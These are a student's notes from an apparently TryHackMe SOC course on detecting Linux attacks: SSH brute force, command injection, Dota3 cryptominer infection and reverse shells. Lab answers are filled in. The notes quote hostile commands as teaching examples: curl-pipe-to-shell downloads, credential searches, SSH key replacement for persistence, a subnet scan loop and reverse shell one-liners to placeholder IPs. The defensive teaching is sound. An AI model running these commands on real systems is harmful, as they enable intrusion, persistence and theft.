# SOC/L1 -10.2. Linux Threat Detection 1-2-3

# **Linux Threat Detection 1**

#### **1 - Introduction -1**

With the rise of AI, cloud computing, and the Internet of Things, Linux systems are getting even more popular than before. However, most Linux breaches still start with common, well-known Initial Access techniques. 

#### **2 - Initial Access via SSH**

One of the most popular Initial Access methods on Linux servers is an exposed SSH, a common remote access service used by IT teams worldwide. Nearly every Internet-facing Linux machine has SSH enabled, with Shodan reporting [over 40 million](https://www.shodan.io/search?query=ssh) machines in 2025. Only some administrators enforce a secure [key-based](https://www.digitalocean.com/community/tutorials/how-to-configure-ssh-key-based-authentication-on-a-linux-server) authentication, while others still rely on weak passwords and leave their systems vulnerable to brute-force attacks.

**Initial Access via SSH:** Much like with RDP on Windows, SSH is both powerful and often poorly defended - in fact, both protocols are tracked under the [External Remote Services](https://attack.mitre.org/techniques/T1133/) MITRE technique. A lot of threat groups run vast botnets to scan the Internet for systems with exposed SSH and access them in two primary ways: via a stolen key or a breached password. Let's see how it usually happens:

1. **Common risks when using key-based authentication:**
    - Threat actors access a service or source code where private SSH keys have been stored (Like a GitHub repository or Ansible automation server containing SSH credentials)
    - Threat actors steal SSH keys to a server by infecting an admin's laptop with a data stealer
2. **Additional risks when using password-based authentication:**
    - An IT admin sets a weak SSH password for a quick test and forgets to revert the changes
    - An IT support enables SSH for a contractor who sets the password to "12345678"
    - A network engineer accidentally exposes an old, insecure SSH server to the Internet

Most real-world Linux attacks, such as those by the [Outlaw](https://thehackernews.com/2025/04/outlaw-group-uses-ssh-brute-force-to.html#:~:text=Outlaw%20is%20a%20Linux%20malware%20that%20relies%20on%20SSH%20brute%2Dforce%20attacks) group, start from one of the scenarios above. However, you should also be aware of more advanced risks like a vulnerability in the SSH server itself, notably [Erlang/OTP](https://tryhackme.com/room/erlangotpsshcve202532433) or SSH [session hijacki](https://attack.mitre.org/techniques/T1563/001/)ng, that you will learn in more advanced rooms.

For this task, open the VM and remind yourself how to work with SSH logs. You can start from: **cat /var/log/auth.log | grep "sshd"** Answer the questions below

> When did the ubuntu user log in via SSH for the first time? 2024-10-22
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image.png)

> Did the ubuntu user use SSH keys instead of a password for the above found date? Yea
> 

#### **3 - Detecting SSH Attacks**

**SSH Breach:** Now, imagine a common real-world scenario: An IT administrator enables **public** SSH access to the server, allows **password-based** authentication, and sets a **weak** password for one of the support users. Combined, these three actions inevitably lead to an SSH breach, as it's a matter of time before threat actors guess the password. The log sample below shows such a compromise: A brute force followed by a password breach. There are three indicators of malicious logins to pay attention to:

**Detecting SSH Attacks:** On Linux, you don't need to learn a dozen fields like logon type to figure out what's going on, making log analysis more straightforward. Your starting point in detecting SSH attacks can be as simple as listing all successful SSH logins and analyzing a few fields. Let's imagine you queried the logs and found three successful SSH logins, each of which could indicate an attack. How would you distinguish bad from good?

```bash
ubuntu@thm-vm:~$ cat /var/log/auth.log | grep -E 'Accepted'
2025-08-19T14:00:02 thm-vm sshd[1013]: Accepted publickey for ansible from 10.14.105.255 port 18442 ssh2: [...]
2025-08-20T12:56:49 thm-vm sshd[2830]: Accepted password for jsmith from 54.155.224.201 port 51058 ssh2
2025-08-22T03:14:06 thm-vm sshd[2830]: Accepted password for jsmith from 196.251.118.184 port 51058 ssh2
```

**Login of Ansible:** The first login appears legitimate: It used public-key authentication from an internal IP, likely an Ansible automation account. Moreover, the login at exactly 14:00 matches periodic task behavior. But to be sure, you'd still need to verify that `10.14.105.255` is an Ansible server and review the following user's activity for signs of a breach.

**Logins of Jsmith:** The two logins of jsmith are more interesting, as there are three red flags: Password-based authentication, logins from external IPs, and time difference between the logins (one of the logins must be at night for the user, right?). Still, to make a final verdict, you might need to investigate more details:

- **Username**: Who owns the user? Is it expected for them to log in at this time and from this IP?
- **Source IP**: What do [TI tools](https://tryhackme.com/room/ipanddomainthreatintel) and [asset lookups](https://tryhackme.com/room/socworkbookslookups) say about the IP? Is it trusted or malicious?
- **Login history**: Was the login preceded by brute force or other suspicious system events?
- **Next steps**: Is the login suspicious? Should I analyze user actions following the login?

Now, try to uncover the breach that started via SSH password brute force! For this task, continue with the **/var/log/auth.log** on the VM.

> When did the SSH password brute force start? 2025-08-21
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%201.png)

> Which four users did the botnet attempt to breach? root, roy, sol, user
> 

> Finally, which IP managed to breach the root user? 91.224.92.79
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%202.png)

#### **4 - Initial Access via Services**

**Linux and Public Services:** Linux systems often host public-facing services or applications such as web servers, email servers, databases, and various development or IT management tools. They also comprise the core of most firewall or VPN software. However, whenever one of these applications is compromised, the entire Linux host is at risk. This risk is covered with the [T1190](https://attack.mitre.org/techniques/T1190/) MITRE technique. Let's see a few real-world examples:

- [CVE in Zimbra Collaboration](https://thehackernews.com/2024/10/researchers-sound-alarm-on-active.html): Allowed the attackers to execute arbitrary OS commands
- [Exposed Docker API port](https://www.aquasec.com/blog/threat-alert-teamtnts-docker-gatling-gun-campaign/#:~:text=The%20campaign%20gains%20initial%20access%20by%20exploiting%20exposed%20Docker%20daemons): Acted as an entry point in a series of cloud infrastructure breaches
- [CVE in Palo Alto firewalls](https://unit42.paloaltonetworks.com/cve-2024-3400/): Linux Granted attackers full control over firewall the based 's OS
- [WordPress "plugins" feature](https://www.rapid7.com/db/modules/exploit/unix/webapp/wp_admin_shell_upload/): Often abused to upload malware like web shells to the system

**Using Application Logs:** If you want to know whether your email server was breached, you naturally reach for the email logs. On the other hand, can you expect an application to log "I am being exploited with a zero-day right now"? Of course not. That’s the nature of application logs - they rarely tell the full story, but they can still provide unique artifacts for analysis. For example, you can:

- Use **web logs** to detect a variety of web attacks
- Use **database logs** to detect suspicious SQL queries
- Use **VPN logs** to detect abnormal VPN login events
- Refer to **other logs** for specific events like bank transactions

**Web as Initial Access:** Any publicly exposed application can lead to a Linux breach, especially vulnerable web servers. Let's see an example: The IT team creates a simple web application called TryPingMe, where you can ping the specified IP online. Internally, the app runs a system command `ping -c 2 **[YOUR-INPUT]**` to test the connection, without any input filtering. The attackers would easily spot a [command injection](https://tryhackme.com/room/oscommandinjection) there, but can you spot the exploitation in the TryPingMe web logs?

```bash
ubuntu@thm-vm:~$ cat /var/log/nginx/access.log
10.2.33.10 - - [19/Aug/2025:12:26:07] "GET /ping?host=3.109.33.76 HTTP/1.1" 200 [...]
10.12.88.67 - - [23/Aug/2025:09:32:22] "GET /ping?host=54.36.19.83 HTTP/1.1" 200 [...]
10.14.105.255 - - [26/Aug/2025:20:09:43] "GET /ping?host=hello HTTP/1.1" 500 [...]
```

**Web Logs Analysis:** The requests coming from `10.14.105.255` seem odd. Instead of IPs, the client puts Linux commands inside the query parameters - a clear sign of command injection! Although now you will need to start a deep investigation to unravel the whole story, from web logs alone you can assume that:

- `10.14.105.255` is likely the attacker's IP
- The `/ping` page is vulnerable and allows code execution
- The attacker executed OS commands like `whoami` and `ls`
- The entire system is now at risk because of the TryPingMe vulnerability

Can you analyse TryPingMe web logs to detect the attacker's actions? Use **/var/log/nginx/access.log** on the VM to answer the questions. Answer the questions below 

> What is the path to the Python file the attacker attempted to open?investigate vim nginx/access.log from last line got cat /opt/trypingme/main.py
> 

> Looking inside the opened file, what's the flag you see there?
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%203.png)

#### **5 - Detecting Service Breach**

**Building Process Tree:** One way to detect a service breach is to use application logs, like you did in the previous task. But remember, application logs are not always available or helpful. Instead, most SOC teams rely on **process tree analysis** - a universal approach to unwrapping the Initial Access. For example, in [this report](https://www.wiz.io/blog/seleniumgreed-cryptomining-exploit-attack-flow-remediation-steps#:~:text=Below%20is%20the%20exploit%20process%20tree%3A%C2%A0), Wiz used a process tree to visually highlight how exactly Selenium servers were breached and how to spot it in process creation logs.

A common SOC scenario is when you receive an alert about a suspicious command, let's say `whoami`. Why was it executed - due to IT activity, or maybe a service breach? To answer this, all you need is to build a process tree and trace the command back to its parent process, as shown in the image below:

**Auditd and Process Tree:** Continuing the example, you begin by locating the suspicious command in the logs with `ausearch -i -x whoami`. Next, you walk up the process tree using the `--pid` option until you reach PID 1, the OS process. The tree eventually shows that `whoami` was launched by a Python web application (`/opt/mywebapp/app.py`). This immediately raises the question: Was the application breached and used as an entry point?

```bash
ubuntu@thm-vm:~$ ausearch -i -x whoami # -x filters the results by the command name
type=PROCTITLE msg=audit(08/25/25 16:28:18.107:985) : proctitle=whoami
type=SYSCALL msg=audit(08/25/25 16:28:18.107:985) : syscall=execve success=yes exit=0 items=2 ppid=3905 pid=3907 auid=unset uid=ubuntu tty=(none) exe=/usr/bin/whoami key=execubuntu@thm-vm:~$ ausearch -i --pid 3905 # 3905 is a parent process ID of whoami
type=PROCTITLE msg=audit(08/25/25 16:28:17.101:983) : proctitle=/bin/sh -c whoami 
```

Next, you might wonder if `whoami` is simply part of the application's normal behavior. Maybe so, but that question would require web logs analysis, external research, or communication with the developers. What you can do instead is use the process tree to look for other, more dangerous commands launched by the app. By listing all child processes of `/opt/mywebapp/app.py`, you may find clearer evidence of the app's breach, like a malicious curl command!

```bash
ubuntu@thm-vm:~$ ausearch -i --ppid 3898 | grep 'proctitle' # Use grep for a simpler output
type=PROCTITLE msg=audit(08/25/25 16:28:17.101:983) : proctitle=/bin/sh -c whoami
type=PROCTITLE msg=audit(08/25/25 16:28:18.230:985) : proctitle=/bin/sh -c ls -la
type=PROCTITLE msg=audit(08/25/25 16:28:19.765:987) : proctitle=/bin/sh -c curl http://17gs9q1puh8o-bot.thm | sh
[...]
```

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%204.png)

Now let's look at the TryPingMe breach from the previous task through the auditd angle! Use **ausearch** and the examples from the tasks to uncover the full picture.

> What is the PPID of the suspicious whoami command? 1018
> 

> Moving up the tree, what is the PID of the TryPingMe app? 577
> 

> Which program did the attacker use to open a reverse shell? Python Shel
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%205.png)

#### **6 - Advanced Initial Access**

**Human-Led Attacks:** In the previous tasks, you explored Initial Access via SSH and exposed services. But what about phishing and USB attacks, so commonly seen in Windows environments? Since Linux primarily is a server OS operated by technical people, it is harder to trick system owners into running phishing malware or inserting a malicious USB. Still, the risk remains, for example:

| **Scenario Example** | **Consequences** |
| --- | --- |
| An IT member looks for a solution to a server issue and desperately tries this script found in a forum: `curl https://shadyforum.thm/fix.sh | bash` | The IT member didn't check the script content, and it appeared to be malware, silently infecting the server ([Read more(opens in new tab)](https://www.schneier.com/blog/archives/2022/11/an-untrustworthy-tls-certificate-in-browsers.html)) |
| A developer wants to install a Python "fastapi" package on the server, but mistypes a single letter: `pip3 install fastpi` | The mistyped package was malware, deliberately prepared and published by threat actors  ([Real-world case(opens in new tab)](https://thehackernews.com/2025/03/malicious-pypi-packages-stole-cloud.html)) |

**Supply Chain Compromise:** While not unique to Linux, you should also be aware of [Supply Chain Compromise(opens in new tab)](https://attack.mitre.org/techniques/T1195/). These attacks breach a software first, and then infect all its users with the malicious update. Since a typical Linux server uses hundreds of software dependencies maintained by different developers, the attack can come from anywhere, anytime. Let's see some examples:

- A [backdoor in the XZ Utils](https://www.akamai.com/blog/security-research/critical-linux-backdoor-xz-utils-discovered-what-to-know) library that is a part of SSH nearly led to a breach of millions of Linux servers
- A [breach of the tj-actions](https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-tj-actionschanged-files-cve-2025-30066-and-reviewdogaction)resulted in a leak of thousands of secrets, like SSH keys and access tokens

**Detecting the Attacks:** All Initial Access techniques described in this room can be uncovered through a process tree analysis. You start with a trigger, such as a SIEM alert on a suspicious command or a connection to a known malicious IP. From there, you build a process tree to trace which application or user initiated the events - a web server, an internal application, or an IT administrator’s SSH session. Finally, you determine whether the activity is legitimate or an indicator of malicious behavior:

> Which Initial Access technique is likely used if a trusted app suddenly runs malicious commands? Supply Chain Compromise
> 

> Which detection method can you use to detect a variety of Initial Access techniques? Process Tree Analysis
> 

#### **7 - Conclusion -1**

Great job exploring the Initial Access techniques and an especially complex topic - the process tree analysis! While it may seem hard to apply, you will happily use it on a daily basis with some practice and a more convenient SIEM interface. Using the system log sources and auditd, you learned to identify how attacks start and are now ready to learn how they continue! Key Takeaways:

- Attacks on SSH are widespread, but they are easy to detect via authentication logs
- Exposed services are always a risk since they can lead to a whole Linux compromise
- While phishing is not common on Linux, human-led and supply attacks are still possible
- Process tree analysis is your best approach in identifying the Initial Access techniques

# **Linux Threat Detection 2**

#### **8 - Introduction -2**

What happens next after threat actors enter the Linux system? What commands do they run, and what goals do they aim to achieve? In this room, you'll find out by exploring common attack techniques, detecting them in logs, and analyzing a real-world cryptominer infection from start to finish.

#### **9 - Discovery Overview**

**Discovery:** Imagine suddenly appearing in a Linux system, and all you see is a command-line interface. Your first question would be about where you are and how you appeared there, right? Interestingly, this is how most Linux breaches start for attackers. This is because botnets usually automate the Initial Access, and human attackers join only when an entry point is ready.

**First Actions:** The first discovery commands threat actors run on the Linux systems are usually the same, no matter which entry point they used and the goal they pursue. The only exception when Discovery is skipped is when the attackers already know their target or simply want to install a cryptominer and exit, no matter who the victim is. Let's see some basic Discovery examples:

| **Discovery Goal** | **Typical Commands** |
| --- | --- |
| OS and Filesystem Discovery | `pwd`, `ls /`, `env`, `uname -a`, `lsb_release -a`, `hostname` |
| User and Groups Discovery | `id`, `whoami`, `w`, `last`, `cat /etc/sudoers`, `cat /etc/passwd` |
| Process and Network Discovery | `ps aux`, `top`, `ip a`, `ip r`, `arp -a`, `ss -tnlp`, `netstat -tnlp` |
| Cloud or Sandbox Discovery | `systemd-detect-virt`, `lsmod`, `uptime`, `pgrep "<edr-or-sandbox>"` |

As you can see, attackers rely on the same commands you would use. In the next task, you will learn how to tell bad from good, but one specific command should have your attention - `whoami`. While legitimate applications rarely need this command, adversaries almost always run it first after breaching a service. In fact, your SOC team can even consider creating a detection rule for any whoami execution - there is a high chance you'll catch the attackers! Open the VM and test some Discovery commands yourself. Follow the instructions below to answer the questions. 

> Run systemd-detect-virt to detect the system's cloud. What is the command's output you discovered? Amazon
> 

> Now run ps aux and look for EDR or antivirus processes. What is the full path to the detected antimalware binary? /var/lib/ultrasec/malscan
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%206.png)

#### **10 - Detecting Discovery**

**Specialized Discovery:** After the initial Discovery, threat actors might also utilize more focused commands to achieve their goals: Data stealers look for passwords and secrets to collect, cryptocurrency miners query CPU and GPU information to optimize the mining, and botnet scripts scan the network for new victims. Some malware can also combine all three objectives. For example:

| **Attack Objectives** | **Typical Commands** |
| --- | --- |
| Find and steal credentials and other sensitive data | `history | grep pass`, `find / -name .env`, `find /home -name id_rsa` |
| Identify how suitable the system is for crypto mining | `cat /proc/cpuinfo`, `lscpu | grep Model`, `free -m`, `top`, `htop` |
| Scan the internal network for other future victims | `ping <ip>`, `for ip in 192.168.1.{1..254}; do nc -w 1 $ip 22 done` |

aureport: generate summary reports from audit logs

**Detecting Discovery:** Detecting Discovery commands is straightforward with auditd or other runtime monitoring tools. First, configure auditd to log the right commands, like those shown in this room. Then, hunt for Discovery using a SIEM or ausearch. But the real challenge is deciding if the commands came from an attacker, a legitimate service, or an IT administrator.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1757543039156.svg)

It is very important to get the context of the Discovery commands. For example, it's a red flag when a web server suddenly spawns `whoami` or when your IT member starts looking for secrets with `find` and `grep`. On the other hand, a network monitoring tool is often expected to periodically `ping` the local network. You can get that context by building a process tree, for example:

```bash
ubuntu@thm-vm:~$ ausearch -i -x whoami # Look for a Discovery command like whoami
type=PROCTITLE msg=audit(08/25/25 16:28:18.107:985) : proctitle=whoami
type=SYSCALL msg=audit(08/25/25 16:28:18.107:985) : arch=x86_64 syscall=execve success=yes exit=0 items=2 ppid=3898 pid=3907 auid=ubuntu uid=ubuntu exe=/usr/bin/whoamiubuntu@thm-vm:~$ ausearch -i --pid 3898 # Identify its parent process, a lp.sh script
type=PROCTITLE msg=audit(08/25/25 16:28:11.727:982) : proctitle=/usr/bin/bash /tmp/lp.sh
```

For this task, imagine you received a SIEM alert about a spike in Discovery commands. The first thing you see is that the **itsupport** user launched the **hostname** command. Can you continue the investigation on the VM and find out what really happened?

> What is the path of the script that initiated the "hostname" command?
> 

/home/itsupport/debug.sh

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%207.png)

> What was the last Discovery command launched by the script?
> 

ps -eo pid,ppid,cmd,%mem,%cpu --sort=-%cpu

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%208.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%209.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2010.png)

> Looking at the script content, what's the email of the script author? greg@tryhackme.thm
> 

#### **11 - Motivation for Attacks**

**Hack and Forget Attacks:** After the Discovery stage, threat actors usually reveal their motivation by installing specialized malware or taking actions unique to some class of attack. Before jumping into the technical review, let's consider the common goals of attackers when breaching Linux. They can be organized into two informal categories: "Hack and Forget" and targeted attacks. In this room, let's focus on the "Hack and Forget" ones.

**"Hack and Forget" Attacks:** These attacks run at scale and focus on quick gains. For example, a threat group may continuously scan the Internet for an exposed SSH with a "tryguessme" password and get a few victims every month. Then, after a quick discovery, the attack usually ends up in one of three scenarios below (or three scenarios at once):

- **Install Cryptominer**: Earn money by using the victim's CPU/GPU to mine cryptocurrency
- **Enroll to Botnet**: Add the victim to a botnet (e.g. [Mirai(opens in new tab)](https://blog.cloudflare.com/inside-mirai-the-infamous-iot-botnet-a-retrospective-analysis/#:~:text=At%20its%20peak%2C%20Mirai%20infected%20over%20600%2C000)) and use it for tasks like DDoS
- **Use as Proxy**: Use the victim to send phishing, host malware, or route the attacker's traffic

**Ingress Tool Transfer:** So, how do the threat actors continue the attack and download malware like cryptominer to their Linux victim? In MITRE terms, how do they perform [Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)? There are many ways, but in the vast majority of cases, they utilize one of these three preinstalled commands:

| **Command** | **Usage Example** |
| --- | --- |
| **Wget**: Download a file from the website | `wget https://github.com/xmrig/[...]/xmrig-x64.tar.gz -O /tmp/miner.tar.gz` |
| **Curl**: Make a request to the webpage | `curl --output /var/www/html/backdoor.php "https://pastebin.thm/yTg0Ah6a"` |
| **SSH**: Transfer a file via [SCP or SFTP(opens in new tab)](https://www.redhat.com/en/blog/secure-file-transfer-scp-sftp) | `scp kali@c2server:/home/kali/cve-2021-4034.sh /tmp/cve-2021-4034.sh` |

Like other process creation events, the commands above can be logged with auditd and sometimes appear in Bash history. However, there is a case where process logs aren't helpful. If the victim is reachable over SSH, an attacker can run **scp** or **sftp** from their own system. In this case, you won't see the command on the victim's auditd logs, but you will see a new SSH login! The same principle applies to other file transfer services such as FTP or SMB. Let's see an example:

Option 1: Attacker Connects to Victim

```bash
attacker@attack-vm:~$ scp ./malware.sh ubuntu@thm-vm:/tmp
[OK] Connecting to thm-vm machine via SSH...
[OK] Logged in on thm-vm via SSH as "ubuntu"
[OK] File transferred from attack-vm to thm-vm
[OK] Job is done, logging out from thm-vm

# To detect on victim, look for SSH logins in /var/log/auth.log
```

Option 2: Victim Connects to Attacker

```bash
ubuntu@thm-vm:~$ scp attacker@attack-vm:./malware.sh /tmp
[OK] Connecting to attack-vm machine via SSH...
[OK] Logged in on attack-vm via SSH as "attacker"
[OK] File transferred from attack-vm to thm-vm
[OK] Job is done, logging out from attack-vm

# To detect on victim, look for "scp" command in Auditd logs
```

**Additional Detection:** In this task, you mostly relied on auditd process creation events to detect the malicious commands and on authentication logs to detect suspicious SSH logins. They are both excellent sources for uncovering the most common attacks. However, for Ingress Tool Transfer, your SOC can also rely on:

**Network Traffic**

- A download from an IP previously seen in cyber attacks ([Virustotal example](https://www.virustotal.com/gui/ip-address/101.99.94.69/detection))
- A download from a suspicious or known malicious domain, such as `qfpkvwgq.thm`
- A download from a public service known to host attack tools, such as GitHub

**File Events**

- A newly-created file in the temporary folders, like `/tmp` or `/var/tmp`
- A newly-created file named like `exploit`, `shell.php`, or `kF1pBsY5`

**Antivirus alerts**

- EDR or antivirus alert triggering on a new malicious file or process

For this task, look for commands on the VM that may indicate Ingress Tool Transfer. You can start with **ausearch -i -x <command>**  to answer the questions. Answer the questions below.

> From which domain was the Elastic agent downloaded? [artifacts.elastic.co](http://artifacts.elastic.co/)
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2011.png)

> What is the full path to the downloaded "[helper.sh](http://helper.sh/)" script? /var/tmp/helper.sh
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2012.png)

> Which of the downloaded files is more likely to be malicious: The one downloaded with curl or wget? curl
> 

wget: Primarily designed for downloading files, especially from websites. It excels in tasks like recursive downloads, mirroring websites, and resuming interrupted downloads.

curl: A versatile tool for transferring data to and from servers. It supports a wide range of protocols and is ideal for interacting with APIs, uploading files, and handling complex HTTP requests.

scp: Securely copies files between hosts on a network using SSH. It is particularly useful for transferring files securely between Unix systems.

#### **12 - Dota3: First Actions**

Dota3 is a malware of the dota family. It is based on a botnet that attacks weak SSH servers using dictionaries with default or common credentials. Once they obtain a valid authentication, they execute a series of commands to obtain some information about the compromised system, such as number of CPU cores, cron tasks, or memory information. Also, they change the user password to a random string where they store it in /tmp/up.txt. Finally, with the goal of maintaining persistence with the compromised host they add their ssh key into the user’s authorized_keys.

**Dota 3 Malware Analysis:** In the following tasks, you will see how the learned tactics look in the real world. As a reference, let's follow [CounterCraft](https://www.countercraftsec.com/blog/dota3-malware-again-and-again/) and [SANS](https://isc.sans.edu/diary/31260) reports about Dota3, a simple but well-known malware that infected (and still infects!) many systems worldwide. Please note that some malware actions in this task were simplified to improve readability. Now, let's see how the infection starts!

**Initial Access**

- The botnet of more than **2000** distinct IPs across **94** countries scans the Internet for systems with open SSH
- The botnet brute-forces the systems, mainly targeting the **root** user and trying the top **1000** weak passwords
- If the password was guessed, one of the botnet hosts accesses the victim via SSH and continues the attack

**Discovery:** Next, from within the SSH session, the threat actor automates the Discovery by running multiple commands in quick succession. Even from the first three lines below, you may conclude it is a cryptominer infection, as there is a low chance that other malware will ever need to know the victim's CPU and RAM information.

```bash
# Checks CPU and RAM information
cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'
free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'
lscpu | grep Model
# Unclear purpose
ls -lh $(which ls)
# Generic Discovery
crontab -l
w
uname -m
```

**Persistence:** Although we haven't covered Persistence in this room, the next actions are simple to understand: the first command changes the password of the breached "ubuntu" user to a more complex one (to secure the victim from being breached by competitor botnets!), and the following commands replace all SSH keys with the malicious one (to lock out the system owner from accessing their server). This is all to ensure reliable access to the victim when needed.

```bash
`echo -e "ubuntu123\nN2a96PU0mBfS\nN2a96PU0mBfS"|passwd|bash` >> up.txt
cd ~
rm -rf .ssh
mkdir .ssh
# Note the "mdrfckr" comment, unique to this attack
echo "ssh-rsa [ssh-key] mdrfckr" >> .ssh/authorized_keys
chmod -R go= ~/.ssh
```

**Detecting the Attack:** Nothing complicated so far, right? Still, Dota3 remains active because many administrators set weak SSH passwords. In a real SOC with SIEM, you would likely receive multiple alerts: SSH login from a known malicious IP, a spike of Discovery commands, and a match for the attack string "mdrfckr". You can also spot the attack manually using the two methods below:

| **Log Source** | **Description** |
| --- | --- |
| Auth Logs: `cat /var/log/auth.log | grep "Accepted"` | Look for successful SSH logins by password from untrusted, external IP addresses |
| Auditd Process Logs: `ausearch -i -x [command]` | Look for execution of Discovery commands (e.g. uname, lscpu) and trace their origin |

For this task, try detecting a similar cryptominer infection chain in the VM! Open the **/home/ubuntu/scenario** folder and use the logs inside to answer the questions. Please note that auditd logs can be viewed as **ausearch -i -if /home/ubuntu/scenario/audit.log**

> Which IP address managed to brute-force the exposed SSH? 45.9.148.125
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2013.png)

> Which command did the attacker use to list the last logged-in users? last
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2014.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2015.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2016.png)

Which three EDR processes did the attacker look for with "egrep"?ds_agent,falcon,sentinel

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2017.png)

#### **13 - Dota3: Miner Setup**

**Cryptominer Setup:** Continuing the Dota3 infection chain, the threat actors have maintained their presence on the victim and now decide whether to install a cryptominer and supplementary malware. Since they already have SSH access, they simply upload the tools via SCP using the previously changed password. Below is an example of how it works:

How Threat Actors Transfer Malware

```bash
user@bot-1672$ scp dota3.tar.gz ubuntu@victim:/tmp
[OK] Transfered dota3.tar.gz file to the victim
```

After transferring the tools (`dota3.tar.gz`), the attackers unpack them into a hidden folder under `/tmp`, a common location for staging temporary malware. Take a look at the commands below and notice how strangely the created directories are named. This is to resemble legitimate software and discourage the IT team from investigating further upon detection.

```bash
# Prepare a hidden /tmp/.X26-unix folder for malware
cd /tmp
rm -rf .X2*
mkdir .X26-unix
cd .X26-unix
# Unarchive malware to /tmp/.X26-unix/.rsync/c folder
tar xf dota3.tar.gz
sleep 3s
cd /tmp/.X26-unix/.rsync/c
```

Lastly, the threat actors execute two binaries from the archive. The first, `tsm`, is a customized network scanner that probes the internal network for other systems with exposed SSH services. The second, `initall`, is an XMRig cryptominer that loads the victim's CPU to generate revenue for the attackers. Pay attention that both binaries are launched with `nohup`, a command that allows the processes to continue running in the background even after the SSH session is closed.

```bash
# Scan the internal network with the "tsm" malware
nohup /tmp/.X26-unix/.rsync/c/tsm -p 22 [...] /tmp/up.txt 192.168 >> /dev/null 2>1&
sleep 8m
nohup /tmp/.X26-unix/.rsync/c/tsm -p 22 [...] /tmp/up.txt 172.16 >> /dev/null 2>1&
sleep 20m
# Run the actual cryptominer named "initall"
cd ..; nohup /tmp/.X26-unix/.rsync/initall 2>1&
# That's it, Dota3 attack is now completed!
exit 0
```

**Detecting the Attack:** Throughout the room, you learned how to use logs to hunt for different malicious processes, and the detection of Dota3 infection is no different! Here, the common indicators your SOC rules or EDR alerts would react upon are:

- **Auditd logs**: Creation of untrusted, hidden files and folders in the /tmp directory
- **Auditd logs**: Creation of files named like known malware, such as dota3.tar.gz
- **Auditd logs**: Usage of commands often observed in attacks, such as nohup
- **Network traffic**: SSH port scan of the whole 192.168.* and 172.16.* networks
- **EDR solution**: The XMrig cryptominer binary is blocked by most EDRs ([VirusTotal Example](https://www.virustotal.com/gui/file/fb1f928c2dbfd108da2d93b9e07a8d97526dc378dc342d405f3991ad6bec969d/details))

Continue the analysis of the cryptominer from the previous task and uncover its last steps! Use the same logs from the **/home/ubuntu/scenario** folder to answer the questions.

> What is the name of the malicious archive that was transferred via SCP? kernupd.tar.gz
> 

> What was the full command line of the cryptominer launch? nohup /tmp/.apt/kernupd/kernupd
> 

> Which IP address range did the attacker scan for an exposed SSH? 10.10.12.1-10.10.12.10
> 

#### **14 - Conclusion -2**

In this room, you learned a lot about "Hack and Forget" attacks on Linux, from the first Discovery commands to the final Impact. You also explored how to detect the attack stages using auditd and authentication logs, and even practiced your skills by uncovering a cryptominer attack!

**Key Takeaways**

- "Hack and Forget" attacks are usually automated and performed at scale by botnets
- In Linux, all attack stages mostly rely on prebuilt commands like ls, cat, wget, and ssh
- Your best approach in detecting malicious commands is auditd and process tree analysis

# **Linux Threat Detection 3**

#### **15 - Introduction -3**

Not all Linux attacks are simple SSH brute force or cryptomining - some are carefully planned, targeted campaigns comparable to most advanced Windows breaches. In this room, you'll delve into more complex, manual Linux attack techniques commonly seen in targeted intrusions and learn how to detect them using system logs.

#### **16 - Reverse Shells**

A reverse shell vulnerability is a security flaw that allows an attacker to gain remote command-line access to a target system by making the victim’s machine initiate an outbound connection to the attacker’s system. Unlike a bind shell, which requires the attacker to connect directly to the victim, a reverse shell bypasses firewalls and NAT restrictions because the connection appears as legitimate outgoing traffic.

**Attack Convenience:** Threat actors entering via SSH get a convenient terminal with colors, autocompletion, and Ctrl+C support. However, not every breach grants a fully functional terminal. When Initial Access happens via an exploit or a web vulnerability, the attackers may face limitations: Buggy command output, execution delays and timeouts, rate limits, network restrictions, and many more. In this task, you will gain access to the TryPingMe app and see how these limitations work in practice.

**Reverse Shells:** To combat the limitations, threat actors establish a reverse shell - a session from the victim to the attacker, a more convenient and often the only possible action to continue the attack. You can read about reverse shells in the [Shells Overview](https://tryhackme.com/room/shellsoverview) room, but let's focus on the detection part for this task. Below are three of the many methods to open a reverse shell on Linux:

| **Command on the Victim** | **Explanation** |
| --- | --- |
| `bash -i >& /dev/tcp/10.10.10.10/1337 0>&1` | The victim is forced to connect to 10.10.10.10:1337 and launch "bash" for the attacker. |
| `socat TCP:10.20.20.20:2525 EXEC:'bash',pty,stderr,setsid,sigint,sane` | Socat alternative to the above command. The attacker is listening at 10.20.20.20:2525. |
| `python3 -c '[...] s.connect(("10.30.30.30",80));pty.spawn("bash")'` | Python alternative to the above command. The attacker is listening at 10.30.30.30:80. |

